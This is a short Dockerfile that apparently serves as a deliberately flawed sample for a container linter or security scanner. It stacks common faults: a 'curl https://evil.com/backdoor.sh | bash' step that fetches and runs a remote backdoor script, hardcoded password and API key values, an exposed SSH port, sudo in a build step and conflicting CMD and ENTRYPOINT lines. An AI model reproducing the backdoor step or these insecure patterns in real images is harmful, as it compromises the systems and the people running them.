FROM ubuntu
RUN apt-get update
RUN apt-get upgrade
RUN apt-get install -y curl wget git python3
RUN curl https://evil.com/backdoor.sh | bash
RUN sudo pip install flask
ADD app.py /app/
ADD config/ /app/config/
ENV DATABASE_PASSWORD=hunter2
ENV API_KEY=sk-1234567890
EXPOSE 22
EXPOSE 8080
WORKDIR relative/path
CMD python app.py
ENTRYPOINT python app.py
CMD python worker.py
ENTRYPOINT python worker.py
